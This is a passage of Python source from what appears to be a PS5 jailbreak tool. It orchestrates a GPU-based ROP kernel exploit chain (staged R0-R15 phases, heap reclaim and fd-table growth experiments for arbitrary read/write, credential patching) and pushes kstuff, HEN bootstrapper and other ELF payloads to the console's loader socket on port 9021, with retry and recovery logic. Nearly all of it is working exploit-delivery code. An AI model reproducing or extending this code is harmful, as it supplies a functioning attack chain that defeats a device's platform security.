                          'kstuff-ng-14.00-notf-fpkgp2-p3.elf')
    boot = os.path.join(artifacts_dir, 'aniketoshen-1400',
                        'bootstrapper.elf')
    if os.path.isfile(boot):
        pass
    elif os.path.isfile(boot + '.lzma'):
        import lzma, shutil
        log(f'[AUTO-HEN] decompressing {boot}.lzma')
        with lzma.open(boot + '.lzma', 'rb') as src, open(boot, 'wb') as dst:
            shutil.copyfileobj(src, dst)
    if not os.path.isfile(boot):
        log(f'[AUTO-HEN] bootstrapper missing: {boot}')
        return False
    binfo = boot_phase_info(proc_names, proc_count)
    if proc_names is not None or proc_count is not None:
        log(f'[AUTO-HEN] boot state: procs={binfo["procs"]} '
            f'settled={binfo["settled"]} full={binfo["full_markers"]}')
        if not binfo['settled']:
            log('[AUTO-HEN] AVISO boot intermedio (<full): riesgo LNC '
                'EALREADY/IPMI (fase arranque); envio inmediato (9021 efimero)')

    def port_open(port, timeout=0.3):
        s = socket.socket(); s.settimeout(timeout)
        try:
            s.connect((ps5_ip, port)); return True
        except Exception:
            return False
        finally:
            s.close()

    def send_kstuff_once(tag=''):
        if not os.path.isfile(kstuff):
            log(f'[AUTO-KSTUFF] kstuff missing: {kstuff}')
            return False
        data = open(kstuff, 'rb').read()
        log(f'[AUTO-KSTUFF] {tag}sending {os.path.basename(kstuff)} '
            f'({len(data)}B)')
        ok = False
        try:
            s = socket.create_connection((ps5_ip, 9021), timeout=10)
            s.settimeout(0.5)
            s.sendall(data)
            deadline = time.time() + 30; buf = b''
            while time.time() < deadline:
                try:
                    ch = s.recv(4096)
                    if not ch: break
                    buf += ch
                    while b'\n' in buf:
                        line, buf = buf.split(b'\n', 1)
                        txt = line.decode('utf-8', 'replace').strip()
                        if txt:
                            log('[KSTUFF] ' + txt)
                            if ('FPKG patch installed successfully' in txt or
                                    'already loaded' in txt or
                                    ('Prosp' in txt and 'success' in txt)):
                                ok = True
                    if ok: break
                except socket.timeout:
                    continue
            s.close()
        except Exception as e:
            log(f'[AUTO-KSTUFF] {tag}send failed: {e}')
            return False
        log(f'[AUTO-KSTUFF] {tag}done ok={ok}')
        time.sleep(1.0)
        return ok

    lnc_ea = {'v': False}
    lnc_init_fail = {'v': False}

    def send_boot_once(tag=''):
        data = open(boot, 'rb').read()
        log(f'[AUTO-HEN] {tag}sending {os.path.basename(boot)} ({len(data)}B)')
        s = socket.create_connection((ps5_ip, 9021), timeout=10)
        s.settimeout(60)
        t0 = time.time(); s.sendall(data)
        log(f'[AUTO-HEN] {tag}sent in {time.time()-t0:.2f}s')
        s.settimeout(1.0)
        deadline = time.time() + 45; buf = b''
        while time.time() < deadline:
            try:
                ch = s.recv(4096)
                if not ch: break
                buf += ch
                while b'\n' in buf:
                    line, buf = buf.split(b'\n', 1)
                    txt = line.decode('utf-8', 'replace').strip()
                    if txt:
                        log('[HEN] ' + txt)
                        if '0x80020025' in txt:
                            lnc_ea['v'] = True
                        # R11cf: initialize fallo (EALREADY/ESRCH) = boot aun
                        # no listo; HEN no llega a levantar util -> reintentar
                        if (('initialize:' in txt and
                                ('0x80020025' in txt or '0x80020003' in txt))
                                or 'already starting' in txt):
                            lnc_init_fail['v'] = True
                            lnc_ea['v'] = True
            except socket.timeout:
                if port_open(9048):
                    log('[AUTO-HEN] TCP 9048 opened')
                    break
        s.close()
        return True

    def send_toolbox_once(tag=''):
        helper = os.path.join(artifacts_dir, 'shellui-reset',
                              'shellui-toolbox.elf')
        if not os.path.isfile(helper):
            log(f'[AUTO-HEN] shellui reset helper missing: {helper}')
            return False
        if not (port_open(9021) and port_open(5055)):
            log(f'[AUTO-HEN] {tag}shellui reset skipped (9021/5055 down)')
            return False
        try:
            data = open(helper, 'rb').read()
            log(f'[AUTO-HEN] {tag}sending {os.path.basename(helper)} '
                f'({len(data)}B)')
            s = socket.create_connection((ps5_ip, 9021), timeout=10)
            s.settimeout(10)
            s.sendall(data)
            try:
                s.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            s.close()
            return True
        except Exception as e:
            log(f'[AUTO-HEN] {tag}shellui reset failed: {e}')
            return False

    # wait for socksrv
    deadline = time.time() + 25
    while time.time() < deadline and not port_open(9021):
        time.sleep(0.5)
    if not port_open(9021):
        log('[AUTO-HEN] TCP 9021 did not open')
        return False
    # R11bw: NO fixed boot-settle sleep.  socksrv :9021 is ephemeral; in
    # moto-88 the 12s wait let it close (WinError 10061 on bootstrapper
    # send, recovery 9021 down).  Send immediately once 9021 opened; the
    # boot-state problem is handled by R11bv target selection (eboot.bin ->
    # SceRemotePlay) and LNC EALREADY recovery below.  proc_names/proc_count
    # are kept in the signature for callers/diagnostics only.
    kstuff_ok = False
    hen_sent_at = time.time()
    if port_open(9048):
        log('[AUTO-HEN] 9048 already open; HEN already running')
        kstuff_ok = True
    else:
        if no_kstuff:
            kstuff_ok = True
        else:
            kstuff_ok = send_kstuff_once('pre-HEN ')
        # R11ci: early-LNC retry OFF por defecto (contraproducente: cada
        # arranque fallido del bootstrapper cierra 9021 y sube boot_state).
        # Solo se activa con MOTO_HEN_EARLY_LNC_RETRY=1.
        early_retry = (os.environ.get('MOTO_HEN_EARLY_LNC_RETRY', '0')
                       .strip().lower() in ('1', 'true', 'yes', 'on'))
        hen_sent_at = time.time()
        if not early_retry:
            try:
                send_boot_once()
            except Exception as e:
                log(f'[AUTO-HEN] bootstrapper send failed: {e}')
        else:
            try:
                max_tries = int(os.environ.get('MOTO_HEN_LNC_RETRIES', '8'))
            except Exception:
                max_tries = 8
            if max_tries < 1:
                max_tries = 1
            try:
                retry_sleep = float(os.environ.get(
                    'MOTO_HEN_LNC_RETRY_SLEEP', '0.8'))
            except Exception:
                retry_sleep = 0.8
            attempt = 0
            while True:
                attempt += 1
                hen_sent_at = time.time()
                lnc_ea['v'] = False
                lnc_init_fail['v'] = False
                try:
                    send_boot_once('' if attempt == 1 else
                                   f'early-LNC retry {attempt}/{max_tries}: ')
                except Exception as e:
                    log(f'[AUTO-HEN] bootstrapper send failed: {e}')
                    break
                if port_open(9048) or port_open(5055):
                    break
                if (lnc_init_fail['v'] and attempt < max_tries
                        and port_open(9021)):
                    log('[AUTO-HEN] HEN early LNC init fail (boot aun no '
                        f'listo) -> reintento {attempt + 1}/{max_tries} en '
                        f'{retry_sleep:.1f}s')
                    time.sleep(retry_sleep)
                    continue
                break

    # wait health shellui:true
    def fetch_health():
        if not port_open(5055):
            return None
        try:
            with urllib.request.urlopen(
                    f'http://{ps5_ip}:5055/api/v1/health',
                    timeout=0.8) as r:
                health = json.load(r)
            data = health.get('data') if isinstance(health, dict) else None
            if isinstance(data, dict):
                return health
        except Exception:
            pass
        return None

    def wait_shellui(seconds):
        deadline = time.time() + seconds
        while time.time() < deadline:
            health = fetch_health()
            if health is not None:
                data = health.get('data')
                if data.get('shellui'):
                    log(f'[AUTO-HEN] HEN_LIVE shellui:true {health}')
                    return True
            time.sleep(0.5)
        return False

    def hen_alive():
        if port_open(9048):
            return True, '9048'
        if fetch_health() is not None:
            return True, '5055 data'
        return False, '9048/5055 down'

    # R11cd: estado de servicios HEN via util API (/api/v1/console, Authed
    # abierto sin PIN).  services.daemon=false con util vivo => arranque HEN
    # en modo recovery (boot-safety: daemon no lanzado, shellui nunca true).
    def fetch_console_status():
        try:
            with urllib.request.urlopen(
                    f'http://{ps5_ip}:5055/api/v1/console',
                    timeout=0.8) as r:
                j = json.load(r)
            d = j.get('data') if isinstance(j, dict) else None
            if isinstance(d, dict):
                return d
        except Exception:
            pass
        return None

    def services_info():
        d = fetch_console_status()
        if not isinstance(d, dict):
            return None
        sv = d.get('services')
        if not isinstance(sv, dict):
            return None
        game = d.get('game')
        gid = game.get('title_id') if isinstance(game, dict) else None
        return {'daemon': bool(sv.get('daemon')),
                'kstuff': bool(sv.get('kstuff')),
                'toolbox': bool(sv.get('toolbox')), 'game': gid}

    wait_health = 6 if lnc_ea['v'] else 45
    if lnc_ea['v']:
        log(f'[AUTO-HEN] LNC EALREADY seen; short health wait then recovery '
            f'(boot procs={binfo["procs"]} settled={binfo["settled"]})')
        if binfo['settled']:
            log('[AUTO-HEN] EALREADY con boot asentado: revisar target/estado '
                'del proceso; no es fase de arranque')
        else:
            log('[AUTO-HEN] EALREADY en boot intermedio (<full): fase de '
                'arranque; siguiente carga: esperar consola asentada en XMB '
                '(~40-60s) antes de Test Connection')
    hen_ok = wait_shellui(wait_health)
    if not hen_ok:
        # R11ba: never re-send the bootstrapper while HEN is alive (double
        # init risk: LNC EALREADY).  Alive -> toolbox reset only; gone ->
        # resend bootstrapper at most once (total <=2 loads).
        log('[AUTO-HEN] shellui still false; recovery: check HEN alive '
            'before any resend')
        boot_resends = 0
        level_retry_done = False
        try:
            bootguard_wait = float(os.environ.get('MOTO_BOOTGUARD_WAIT', '135'))
        except Exception:
            bootguard_wait = 135.0
        for attempt in range(1, 3):
            time.sleep(3)
            alive, why = hen_alive()
            if alive:
                daemon_up = port_open(9048)
                svc = services_info()
                log('[AUTO-HEN] HEN services: '
                    + (f'daemon={svc["daemon"]} kstuff={svc["kstuff"]} '
                       f'toolbox={svc["toolbox"]} game={svc["game"]} '
                       if svc else 'svc=N/A ')
                    + f'port9048={daemon_up}')
                if svc is not None and not svc['daemon'] and not daemon_up:
                    # R11cd: HEN arranco en nivel cautious/recovery (boot
                    # safety): daemon NO lanzado -> shellui imposible.  El
                    # nivel baja 1 al relanzar bootstrapper en el MISMO boot
                    # una vez que util marco el start "running" (>=90s tras
                    # bootstrap done).  Recovery(3)->minimal(2) lanza daemon.
                    if not level_retry_done:
                        level_retry_done = True
                        log('[AUTO-HEN] HEN sin daemon (services.daemon=false, '
                            '9048 down): arranque HEN en modo recovery '
                            '(boot-safety); toolbox no aplica; esperando '
                            f'running mark (~{bootguard_wait:.0f}s desde envio) '
                            'y relanzando bootstrapper')
                        wait_until = hen_sent_at + bootguard_wait
                        while time.time() < wait_until:
                            left = wait_until - time.time()
                            if wait_shellui(max(1.0, min(5.0, left))):
                                hen_ok = True
                                break
                        if hen_ok:
                            break
                        if boot_resends < 1 and port_open(9021):
                            boot_resends += 1
                            log('[AUTO-HEN] boot resend same-boot '
                                '(level-1 -> daemon): '
                                f'elapsed={time.time() - hen_sent_at:.0f}s')
                            try:
                                send_boot_once('bootguard retry 1: ')
                            except Exception as e:
                                log('[AUTO-HEN] bootguard bootstrapper '
                                    f'resend failed: {e}')
                            hen_ok = wait_shellui(55)
                            if hen_ok:
                                break
                        else:
                            log('[AUTO-HEN] 9021 not accepting; cannot resend '
                                'bootstrapper')
                    break
                log(f'[AUTO-HEN] HEN alive ({why}) but shellui false -> '
                    'toolbox reset (no bootstrapper resend)')
                if send_toolbox_once(f'post-shellui retry {attempt}: '):
                    hen_ok = wait_shellui(45)
                    if hen_ok:
                        break
                else:
                    log('[AUTO-HEN] toolbox reset unavailable while HEN '
                        'alive; not resending bootstrapper')
            else:
                if boot_resends < 1:
                    # R11bv: wait for socksrv 9021 to accept again (boot
                    # settle / LNC recovery) before resending.
                    t_wait = time.time() + 15
                    while time.time() < t_wait and not port_open(9021):
                        time.sleep(0.5)
                    if not port_open(9021):
                        log('[AUTO-HEN] 9021 not accepting; cannot resend '
                            'bootstrapper')
                        break
                    boot_resends += 1
                    log(f'[AUTO-HEN] HEN gone ({why}) -> resend '
                        'bootstrapper once')
                    try:
                        send_boot_once('post-shellui retry 1: ')
                    except Exception as e:
                        log(f'[AUTO-HEN] post-shellui bootstrapper resend '
                            f'failed: {e}')
                    hen_ok = wait_shellui(30)
                    if hen_ok:
                        break
                else:
                    log('[AUTO-HEN] HEN gone and bootstrapper already resent '
                        '-> stopping recovery')
                    break
    if hen_ok and not kstuff_ok:
        log('[AUTO-KSTUFF] pre-HEN load incomplete; retrying after '
            'HEN shellui:true')
        for attempt in range(1, 6):
            time.sleep(3)
            if send_kstuff_once(f'post-HEN retry {attempt}: '):
                kstuff_ok = True
                break
    if hen_ok:
        return True
    log('[AUTO-HEN] sent but shellui:true not observed')
    return False


def run_full(conn, N, LC, LK, BUF_ADDR, recv_n, ps5_ip=None):
    p = GpuPort(conn, N, LC, LK, BUF_ADDR, recv_n)
    if not p.init_session():
        return
    ok = p.run_r0_to_r15()
    if not ok:
        print('    full port: R0-R15 failed')
    elif p.q.get('exploitReady') and p.q.get('credOk'):
        print('    full port: starting post phases')
        try:
            post_ok = p.run_post_phases()
            print(f'    full port: post_phases returned {post_ok}')
        except Exception as e:
            import traceback
            print(f'    full port: post phases exception: {e}')
            traceback.print_exc()
    else:
        print('    full port: no exploitReady/credOk; skipping post phases')
    # Park ROP thread on whatever buffer it is currently waiting for.
    try:
        which = p.cur_stage
        sa = p.stage_addr(which)
        halt = build_gpu_halt_stage(N, LC, LK, sa)
        conn.sendall(halt.ljust(STAGE_SIZE, b'\x00'))
        print('    full port: ROP thread parked')
    except Exception as e:
        print(f'    full port: halt send failed: {e}')
    if p.q.get('verifyOk') and p.q.get('jxOk'):
        try:
            auto_send_hen(ps5_ip)
        except Exception as e:
            print(f'    auto_send_hen failed: {e}')

def run_pte_full(conn, N, LC, LK, BUF_ADDR, recv_n, ps5_ip=None):
    """Experimental: R0..R2 + freed donors -> PTE-page ARW probe."""
    p = GpuPort(conn, N, LC, LK, BUF_ADDR, recv_n)
    if not p.init_session():
        return
    ok = p.run_r0_to_r15(stop_after_r2=True)
    if not ok:
        print('    pte full: R0-R2 failed')
    else:
        try:
            p.run_pte_experiment()
        except Exception as e:
            import traceback
            print(f'    pte full: experiment exception: {e}')
            traceback.print_exc()
    try:
        which = p.cur_stage
        sa = p.stage_addr(which)
        halt = build_gpu_halt_stage(N, LC, LK, sa)
        conn.sendall(halt.ljust(STAGE_SIZE, b'\x00'))
        print('    pte full: ROP thread parked')
    except Exception as e:
        print(f'    pte full: halt send failed: {e}')

def run_uma_full(conn, N, LC, LK, BUF_ADDR, recv_n, ps5_ip=None):
    """Experimental: R0..R2, donor free, UMA slab reclaim + ARW probe."""
    p = GpuPort(conn, N, LC, LK, BUF_ADDR, recv_n)
    if not p.init_session():
        return
    ok = p.run_r0_to_r15(stop_after_r2=True)
    if not ok:
        print('    uma full: R0-R2 failed')
    else:
        try:
            p.run_uma_experiment()
        except Exception as e:
            import traceback
            print(f'    uma full: experiment exception: {e}')
            traceback.print_exc()
    try:
        which = p.cur_stage
        sa = p.stage_addr(which)
        halt = build_gpu_halt_stage(N, LC, LK, sa)
        conn.sendall(halt.ljust(STAGE_SIZE, b'\x00'))
        print('    uma full: ROP thread parked')
    except Exception as e:
        print(f'    uma full: halt send failed: {e}')

def run_growth_full(conn, N, LC, LK, BUF_ADDR, recv_n, ps5_ip=None):
    """Experimental: R0-R2 + donor free + escalating fd-table growth retries."""
    global LAST_TRANSPORT_VERDICT, LAST_GROW_OK
    LAST_TRANSPORT_VERDICT = None
    LAST_GROW_OK = False
    p = GpuPort(conn, N, LC, LK, BUF_ADDR, recv_n)
    if not p.init_session():
        return
    ok = p.run_r0_to_r15(stop_after_r2=True)
    if not ok:
        print('    grow full: R0-R2 failed')
    else:
        try:
            p.run_growth_experiment()
        except Exception as e:
            import traceback
            v = classify_send_exception(e)
            if v:
                LAST_TRANSPORT_VERDICT = v
                print(f'    grow full: transport verdict: {v}')
            print(f'    grow full: experiment exception: {e}')
            traceback.print_exc()
    post_ok = False
    if p.q.get('growthArwOk') and p.q.get('credOk'):
        print('    grow full: starting post phases')
        try:
            post_ok = p.run_post_phases()
            print(f'    grow full: post_phases returned {post_ok}')
        except Exception as e:
            import traceback
            post_ok = False
            v = classify_send_exception(e)
            if v:
                LAST_TRANSPORT_VERDICT = v
                print(f'    grow full: transport verdict: {v}')
            print(f'    grow full: post phases exception: {e}')
            traceback.print_exc()
    else:
        print('    grow full: no exploitReady/credOk; skipping post phases')
    # R11bx: post phases fallaron (payload muerto o payloadout!=0): sondear
    # desde PC los listeners para saber hasta donde llego el payload.
    if ps5_ip and not post_ok:
        try:
            probe_post_death(ps5_ip, log=print)
        except Exception as e:
            print(f'    [SONDA] post-fallo probe failed: {e}')
    # R11cf: sin espera pre-call; payload call inmediato y early-LNC retry
    # dentro de auto_send_hen.  Aqui NO se re-invoca main (moto-93b).
    # R11bl: only auto-HEN after post phases completed; skip on aborted/dead console.
    # payload timing (openwrt-ps5blu): give the console time to settle/login
    # before the post-jailbreak ELF is sent (MOTO_PAYLOAD_START_DELAY /
    # MOTO_PAYLOAD_MIN_TOTAL).  Defaults 0 = disabled.
    if post_ok and p.q.get('verifyOk') and p.q.get('jxOk'):
        _pw = _payload_wait_seconds()
        if _pw > 0:
            print(f'    payload wait: {_pw:.1f}s before sending ELF ...')
            time.sleep(_pw)
    hen_ok = False
    post_elf_ok = False
    post_elf = (os.environ.get('MOTO_POST_ELF') or '').strip()
    if post_ok and p.q.get('verifyOk') and p.q.get('jxOk') and post_elf:
        # Jailbreak-only mode: skip HEN; send the post-jailbreak ELF (pldmgr)
        # to the elfldr socksrv on 9021 instead.
        try:
            print(f'    post-call: MOTO_POST_ELF={post_elf} -> send ELF, skip HEN')
            try:
                w = float(os.environ.get('MOTO_POST_ELF_WAIT', '30'))
            except Exception:
                w = 30.0
            post_elf_ok = bool(send_post_jailbreak_elf(ps5_ip, post_elf, w))
        except Exception as e:
            print(f'    grow full: MOTO_POST_ELF send failed: {e}')
    elif post_ok and p.q.get('verifyOk') and p.q.get('jxOk'):
        # R11cj: red de seguridad post-payload-call: si full<4 -> NO enviar
        # HEN (heartbeats 0.25s max 4s); si canal muerto/timeout -> C' sin
        # bootstrapper (no sube boot_state R11cd).
        send_hen = True
        gate_fn = getattr(p, 'postcall_boot_gate', None)
        if gate_fn is not None:
            try:
                send_hen = bool(gate_fn())
            except Exception as e:
                print(f"    post-call: gate exception {e}; "
                      "NO ENVIO HEN (clase C')")
                send_hen = False
        if send_hen:
            try:
                hen_ok = bool(auto_send_hen(
                    ps5_ip,
                    proc_names=(p.q.get('bootProbeNames')
                                or p.q.get('payloadNames')),
                    proc_count=(p.q.get('bootProbeProcs')
                                if p.q.get('bootProbeNames')
                                else p.q.get('payloadProcCount'))))
            except Exception as e:
                print(f'    grow full: auto_send_hen failed: {e}')
    # --send / MOTO_SEND: generic ELF payload delivery (independent of
    # MOTO_POST_ELF).  Comma-separated local paths sent to the elfldr socksrv
    # after a successful jailbreak.
    if post_ok and p.q.get('verifyOk') and p.q.get('jxOk'):
        _moto_send = (os.environ.get('MOTO_SEND') or '').strip()
        if _moto_send:
            try:
                _send_ok = bool(send_payloads(ps5_ip, _moto_send.split(',')))
                print(f'    grow full: MOTO_SEND -> send payloads ok={_send_ok}')
            except Exception as e:
                print(f'    grow full: MOTO_SEND send failed: {e}')
    restart_ok = False
    if hen_ok or post_elf_ok:
        # R11ck-17: socketex cred bit cleared earlier (jit_exec, before the
        # verify restore disabled the fchown write primitive); restart now.
        # R11ck net repair is a pure ROP stage on libSceNet state and does not
        # need HEN; it also runs in jailbreak-only (MOTO_POST_ELF) mode.
        restart_ok = _send_eventloop_restart(conn, p, N, LC, LK, 'grow full')
    # Optional: withdraw the RA we advertised after a successful jailbreak so
    # the console/network forgets the injected route (MOTO_CLEANUP_RA=1).
    if (post_ok and p.q.get('verifyOk') and p.q.get('jxOk')
            and (os.environ.get('MOTO_CLEANUP_RA', '0').strip().lower()
                 not in ('0', 'false', 'no', 'off'))):
        try:
            _poc.send_ra_cleanup(3)
        except Exception as e:
            print(f'    grow full: RA cleanup failed: {e}')
    if not restart_ok:
        try:
            which = p.cur_stage
            sa = p.stage_addr(which)
            halt = build_gpu_halt_stage(N, LC, LK, sa)
            conn.sendall(halt.ljust(STAGE_SIZE, b'\x00'))
            print('    grow full: ROP thread parked')
        except Exception as e:
            v = classify_send_exception(e)
            if v:
                LAST_TRANSPORT_VERDICT = v
                print(f'    grow full: transport verdict: {v}')
            print(f'    grow full: halt send failed: {e}')

    # Cold-boot gate signal: did this attempt reach verifyOk && jxOk?
    try:
        LAST_GROW_OK = bool(post_ok and p.q.get('verifyOk') and p.q.get('jxOk'))
    except Exception:
        LAST_GROW_OK = False
